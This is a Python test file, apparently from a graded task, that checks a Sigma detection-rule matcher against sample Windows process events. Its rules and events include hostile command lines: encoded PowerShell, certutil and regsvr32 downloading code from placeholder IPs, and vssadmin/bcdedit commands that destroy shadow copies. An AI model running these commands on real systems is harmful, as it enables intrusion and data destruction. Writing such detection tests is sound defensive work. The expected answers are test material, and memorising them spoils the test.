def _proc(image, cmd, user="sahyadri\\riya", parent="C:\\Windows\\explorer.exe", **extra):
    ev = {"EventID": 1, "Image": image, "CommandLine": cmd, "User": user, "ParentImage": parent}
    ev.update(extra)
    return ev

PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"

def t1():
    rule = {"detection": {
        "selection": {"Image|endswith": "\\powershell.exe", "CommandLine|contains": ["-enc", "DownloadString"]},
        "condition": "selection"}}
    evs = [
        _proc(PS, "powershell.exe -NoP -ENC SQBFAFgA"),
        _proc(PS, "powershell.exe Get-ChildItem"),
        _proc("C:\\Tools\\notepad.exe", "notepad.exe -enc"),
        _proc(PS, "powershell (New-Object Net.WebClient).downloadstring('http://192.0.2.7/a')"),
    ]
    got = sigma_match(rule, evs)
    assert got == [0, 3], (
        "inside one map every field must match (AND), a list of values needs any one (OR), and Sigma values "
        f"are case-insensitive, so -ENC and downloadstring count. Expected [0, 3], got {got}")
__t("Map is AND, value list is OR, case-insensitive", t1)

def t2():
    rule = {"detection": {
        "selection": {"Image|endswith": "\\powershell.exe"},
        "filter": {"ParentImage|startswith": "C:\\Program Files\\Backup", "User": "NT AUTHORITY\\SYSTEM"},
        "condition": "selection and not filter"}}
    evs = [
        _proc(PS, "ps", user="NT AUTHORITY\\SYSTEM", parent="C:\\Program Files\\BackupAgent\\agent.exe"),
        _proc(PS, "ps", user="sahyadri\\riya", parent="C:\\Program Files\\BackupAgent\\agent.exe"),
        _proc(PS, "ps", user="nt authority\\system", parent="C:\\Windows\\explorer.exe"),
    ]
    got = sigma_match(rule, evs)
    assert got == [1, 2], (
        "'selection and not filter' drops only events where the whole filter map matches (both parent and "
        f"user). Backslashes that do not escape a wildcard are plain characters. Expected [1, 2], got {got}")
__t("Filters with 'and not'", t2)

def t3():
    rule = {"detection": {
        "sel": {"CommandLine": ["*vssadmin* delete shadows*", "wmic shadowcopy delete", "bcdedit /set ?default? recoveryenabled no"]},
        "condition": "sel"}}
    evs = [
        _proc("C:\\x.exe", "cmd /c vssadmin.exe Delete Shadows /all /quiet"),
        _proc("C:\\x.exe", "WMIC shadowcopy delete"),
        _proc("C:\\x.exe", "wmic shadowcopy delete /nointeractive"),
        _proc("C:\\x.exe", "bcdedit /set {default} recoveryenabled No"),
        _proc("C:\\x.exe", "bcdedit /set {default}} recoveryenabled No"),
    ]
    got = sigma_match(rule, evs)
    assert got == [0, 1, 3], (
        "without a modifier the value must match the WHOLE field: * is any run of characters, ? is exactly "
        "one character. 'wmic shadowcopy delete /nointeractive' has extra text and '{default}}' has one "
        f"character too many. Expected [0, 1, 3], got {got}")
__t("Wildcards * and ? match the whole field", t3)

def t4():
    rule = {"detection": {
        "selection": {"CommandLine|contains|all": ["-w", "hidden", "-nop"]},
        "literal": {"CommandLine|endswith": "\\*.ps1"},
        "condition": "selection or literal"}}
    evs = [
        _proc(PS, "powershell -nop -w hidden -c x"),
        _proc(PS, "powershell -w hidden -c x"),
        _proc(PS, "powershell -File C:\\scripts\\*.ps1"),
        _proc(PS, "powershell -File C:\\scripts\\run.ps1"),
    ]
    got = sigma_match(rule, evs)
    assert got == [0, 2], (
        "|all turns the value list from OR into AND, so all three switches must appear; '\\*' is an escaped "
        f"star, a literal '*' character, so run.ps1 does not match. Expected [0, 2], got {got}")
__t("The all modifier and escaped wildcards", t4)

def t5():
    rule = {"detection": {
        "selection_img": [{"Image|endswith": "\\certutil.exe"}, {"OriginalFileName": "CertUtil.exe"}],
        "selection_cli": {"CommandLine|contains": ["urlcache", "-decode"]},
        "_debug": {"User": "*"},
        "filter_admin": {"User|re": "^SAHYADRI\\\\it-[a-z]+$"},
        "condition": "all of selection_* and not 1 of filter*"}}
    evs = [
        _proc("C:\\Windows\\System32\\certutil.exe", "certutil -urlcache -f http://198.51.100.9/x x.exe"),
        _proc("C:\\Users\\riya\\renamed.exe", "renamed -decode a.b64 a.exe", OriginalFileName="CertUtil.exe"),
        _proc("C:\\Windows\\System32\\certutil.exe", "certutil -hashfile a.exe"),
        _proc("C:\\Windows\\System32\\certutil.exe", "certutil -urlcache x", user="SAHYADRI\\it-mohan"),
        _proc("C:\\Windows\\System32\\certutil.exe", "certutil -urlcache x", user="sahyadri\\it-mohan"),
    ]
    got = sigma_match(rule, evs)
    assert got == [0, 1, 4], (
        "a list of maps is OR (Image or OriginalFileName); 'all of selection_*' needs both selections; "
        "|re is a regular expression and is case-sensitive, so only 'SAHYADRI\\it-mohan' is filtered. "
        f"Expected [0, 1, 4], got {got}")
__t("List of maps, 'all of x*', 'not 1 of filter*' and |re", t5)

def t6():
    rule = {"detection": {
        "a": {"EventID": 4688}, "b": {"EventID": 1}, "c": {"ParentImage": None},
        "condition": "a or b and not c"}}
    evs = [
        {"EventID": 4688, "Image": "x"},                       # a
        {"EventID": 1, "Image": "x"},                          # b and c -> not c false
        {"EventID": 1, "Image": "x", "ParentImage": "p"},      # b and not c
        {"EventID": "4688", "ParentImage": "p"},               # a (number written as text)
        {"EventID": 7, "ParentImage": "p"},
    ]
    got = sigma_match(rule, evs)
    assert got == [0, 2, 3], (
        "'and' binds tighter than 'or', and 'not' tighter than 'and', so this is a or (b and (not c)). "
        "A null value matches a missing field. Numbers compare as text, so 4688 equals '4688'. "
        f"Expected [0, 2, 3], got {got}")
__t("Precedence, null values and numbers", t6, True)

def t7():
    rule = {"detection": {
        "s1": {"Image|endswith": ["\\rundll32.exe", "\\regsvr32.exe"]},
        "s2": {"CommandLine|contains": "javascript:"},
        "s3": {"CommandLine|re": "scrobj\\.dll"},
        "flt": {"ParentImage|startswith": "C:\\Program Files\\"},
        "condition": "(1 of them) and not (flt and s1)"}}
    evs = []
    for i in range(3000):
        k = i % 6
        if k == 0:
            evs.append(_proc("C:\\Windows\\System32\\rundll32.exe", "rundll32 shell32.dll,Control_RunDLL"))
        elif k == 1:
            evs.append(_proc("C:\\Windows\\System32\\rundll32.exe", "rundll32 x", parent="C:\\Program Files\\Vendor\\v.exe"))
        elif k == 2:
            evs.append(_proc("C:\\Windows\\System32\\mshta.exe", "mshta javascript:alert(1)"))
        elif k == 3:
            evs.append(_proc("C:\\Windows\\System32\\regsvr32.exe", "regsvr32 /s /i:http://192.0.2.5/a.sct SCROBJ.DLL"))
        elif k == 4:
            evs.append(_proc("C:\\Windows\\System32\\regsvr32.exe", "regsvr32 /s /i:x scrobj.dll", parent="C:\\Program Files\\V\\v.exe"))
        else:
            evs.append(_proc("C:\\Windows\\System32\\svchost.exe", "svchost -k netsvcs"))
    got = sigma_match(rule, evs)
    want = [i for i in range(3000) if i % 6 in (0, 2, 3)]
    assert got == want, (
        "'them' means every search identifier (except names starting with _); brackets group. Rows 1 and 4 "
        "of every six are filtered (vendor parent and s1), row 5 matches nothing. "
        f"Expected {len(want)} hits starting {want[:6]}, got {len(got)} starting {got[:6]}")
__t("Brackets, '1 of them' and 3,000 events", t7, True)
